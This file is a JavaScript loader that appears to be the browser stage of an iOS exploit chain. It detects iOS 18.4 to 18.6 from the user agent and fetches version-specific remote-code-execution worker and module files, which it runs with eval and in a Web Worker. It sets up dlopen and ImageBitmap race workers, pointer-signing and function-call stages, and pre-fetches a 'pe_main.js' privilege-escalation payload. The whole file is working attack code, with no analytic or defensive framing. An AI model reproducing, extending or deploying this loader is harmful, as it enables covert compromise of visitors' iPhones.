var SERVER_LOG = true;
let logStart = new Date().getTime();
let logEntryID = 0;
var offsets = {};
var slide;
var chipset;
var device_model;
var localHost = ""
function print(x, reportError = false, dumphex = false) {
    let out = ('[' + (new Date().getTime() - logStart) + 'ms] ').padEnd(10) + x;
    if (!SERVER_LOG && !reportError) return;
    let obj = {
        id: logEntryID++,
        text: out,
    }
    if (dumphex) {
        obj.hex = 1
        obj.text = x
    }
    let req = Object.entries(obj).map(([k, v]) => `${encodeURIComponent(k)}=${encodeURIComponent(v)}`).join('&')
    const xhr = new XMLHttpRequest();
    xhr.open("GET", "/log.html?" + req , false);
    xhr.send(null);
}
function log(msg) { print(msg); }
function redirect()
{
    window.location.href = "/404.html"; 
}
function getJS(fname,method = 'GET')
{
    try
    {
        url = fname;
        let xhr = new XMLHttpRequest();
        xhr.open("GET", `${url}` , false);
        xhr.send(null);
        return xhr.responseText;
    }
    catch(e)
    {
       // print("got error in getJS: " + e);
    }
}
const signal = new Uint8Array(8);
const dlopen_worker = `(() => {
  self.onmessage = function (e) {
    const {
      type,
      data
    } = e.data;
    switch (type) {
      case 'init':
        const canvas = new OffscreenCanvas(1, 1);
        globalThis[0] = data;
        createImageBitmap(canvas).then(bitmap => {
          globalThis[1] = bitmap;
          self.postMessage(null);
        });
        break;
      case 'dlopen':
        globalThis[1].close();
        break;
    }
  };
})();`;
const dlopen_worker_blob = new Blob([dlopen_worker], { type: 'application/javascript'});
const dlopen_worker_url = URL.createObjectURL(dlopen_worker_blob);
const ios_version = (function() {
let version = /iPhone OS ([0-9_]+)/g.exec(navigator.userAgent)?.[1];
    if (version) {
        return version.split('_').map(part => parseInt(part));
    }
})();
let workerCode = "";
if(ios_version == '18,6' || ios_version == '18,6,1' || ios_version == '18,6,2')
    workerCode = getJS(`rce_worker_18.6.js?${Date.now()}`); // local version
else
    workerCode = getJS(`rce_worker_18.4.js?${Date.now()}`); // local version
print("[LOADER] ios_version=" + JSON.stringify(ios_version) + " workerCode_len=" + (workerCode ? workerCode.length : 'null'));
print("[LOADER] workerCode first 100 chars: " + (workerCode ? workerCode.substring(0, 100) : 'null'));
// Inject host and SERVER_LOG into worker code so print() works from the start
var host_injection = "var host = " + JSON.stringify(location.origin) + ";\nvar SERVER_LOG = " + SERVER_LOG + ";\n";
// Replace IIFE closing with auto-trigger: call main() inside the IIFE
workerCode = host_injection + workerCode.replace(
    /\}\s*\)\s*\(\s*\)\s*;?\s*$/,
    "try { print('[WORKER] auto-trigger: calling main()'); } catch(e) {}\n" +
    "main().then(function(p_temp) { if(p_temp && !p_temp.addrof) { print('Failed rce, retrying'); main(); } });\n" +
    "})();"
);
let workerBlob = new Blob([workerCode],{type:'text/javascript'});
let workerBlobUrl = URL.createObjectURL(workerBlob);
print("[LOADER] workerBlobUrl=" + workerBlobUrl);
(() => {
    function doRedirect() {
      redirect();
    }
    function main() {
        const dlopen_workers = [];
        async function prepare_dlopen_workers() {
        for (let i = 1; i <= 2; ++i) {
            const worker = new Worker(dlopen_worker_url);
            dlopen_workers.push(worker);
            await new Promise(r => {
            worker.postMessage({
                type: 'init',
                data: 0x11111111 * i
            });
            worker.onmessage = r;
            });
        }
        }
        const iframe = document.createElement('iframe');
        iframe.srcdoc = '';
        iframe.style.height = 0;
        iframe.style.width = 0;
        document.body.appendChild(iframe);
        async function message_handler(e) {
        const data = e.data;
        print("[LOADER] message from worker: " + (data ? JSON.stringify(data).substring(0, 200) : "null"));
        switch (data.type) {
            case 'ready':
            {
                print("[LOADER] Worker ready! Sending stage1_rce...");
                worker.postMessage({
                    type: 'stage1_rce',
                    desiredHost,
                    randomValues,
                    SERVER_LOG
                });
                break;
            }
            case 'redirect':
            {
                doRedirect();
                break;
            }
            case 'prepare_dlopen_workers':
            {
                await prepare_dlopen_workers();
                worker.postMessage({
                type: 'dlopen_workers_prepared'
                });
                break;
            }
            case 'trigger_dlopen1':
            {
                dlopen_workers[0].postMessage({
                type: 'dlopen'
                });
                worker.postMessage({
                type: 'check_dlopen1'
                });
                break;
            }
            case 'trigger_dlopen2':
            {
                dlopen_workers[1].postMessage({
                type: 'dlopen'
                });
                worker.postMessage({
                type: 'check_dlopen2'
                });
                break;
            }
            case 'sign_pointers':
            {
                iframe.contentDocument.write('1');
                worker.postMessage({
                type: 'setup_fcall'
                });
                break;
            }
            case 'slow_fcall':
            {
                iframe.contentDocument.write('1');
                worker.postMessage({
                type: 'slow_fcall_done'
                });
                break;
            }
            default:
            {
                break;
            }
        }
        }
        const randomValues = new Uint32Array(32);
        const begin = Date.now();
        const origin = location.origin;
        let worker = null;
        try {
        print("[LOADER] Worker type: " + typeof Worker + " native: " + (Worker.toString().indexOf('native') > -1));
        try {
            worker = new Worker(workerBlobUrl);
            worker.onmessage = message_handler;
            worker.onerror = function(e) { print("[LOADER] Worker ERROR: " + e.message + " at " + e.filename + ":" + e.lineno); };
            print("[LOADER] Worker created, message_handler attached immediately");
            // 预获取 pe_main.js（主页面异步 XHR，不阻塞 Worker）
            try {
                let peXhr = new XMLHttpRequest();
                peXhr.open("GET", "/pe_main.js?" + Date.now(), true);
                peXhr.onload = function() {
                    if (peXhr.status === 200 || peXhr.status === 0) {
                        print("[LOADER] pe_main.js pre-fetched, len=" + peXhr.responseText.length);
                        worker.postMessage({type: 'pe_main_data', data: peXhr.responseText});
                    } else {
                        print("[LOADER] pe_main.js fetch failed: status=" + peXhr.status);
                    }
                };
                peXhr.onerror = function() { print("[LOADER] pe_main.js fetch error"); };
                peXhr.send();
            } catch(peErr) { print("[LOADER] pe_main.js pre-fetch error: " + peErr); }
        } catch(e) {
            print("[LOADER] Worker creation FAILED: " + e);
        }
        } catch(e) {
            print("[LOADER] Worker creation FAILED: " + e);
        }
        try
        {
        let rceCode = "";
        if(ios_version == '18,6' || ios_version == '18,6,1' || ios_version == '18,6,2')
                rceCode = getJS(`rce_module_18.6.js?${Date.now()}`); // local version
            else
                rceCode = getJS(`rce_module.js?${Date.now()}`); // local version
        try
        {
            eval(rceCode);
            print("[LOADER] rceCode eval success, length=" + (rceCode ? rceCode.length : 'null'));
        }
        catch(e)
        {
            print("[LOADER] rceCode eval FAILED: " + e);
        }
        let desiredHost = "";
        desiredHost = localHost || location.origin;
            // stage1_rce is now sent in response to Worker's 'ready' message (see message_handler)
            print("[LOADER] Waiting for Worker ready signal...");
            {
        var attempt = new check_attempt();
        attempt.start().then((result) => {
            if(!result)
            {
               // print("Retrying");
                attempt.start().then((result) => {
                    if(!result)
                       print("");
                    else
                            {
                        worker.postMessage({
                        type: 'stage1',
                        begin,
                        origin,
                        ios_version,
                        offsets,
                        slide,
                        chipset,
                        device_model,
                        desiredHost,
                        SERVER_LOG
                });
                            }
                        });
                    }
                    else
                    {
                        //WebViewComptability(attempt, iframe);
            worker.postMessage({
                type: 'stage1',
                begin,
                origin,
                ios_version,
                offsets,
                slide,
                chipset,
                device_model,
                desiredHost,
                SERVER_LOG
            });
                    }
        });
            }
        }
        catch(e)
        {
       // print("Got exception on something: " + e);
        }
    }
    main();
  })();
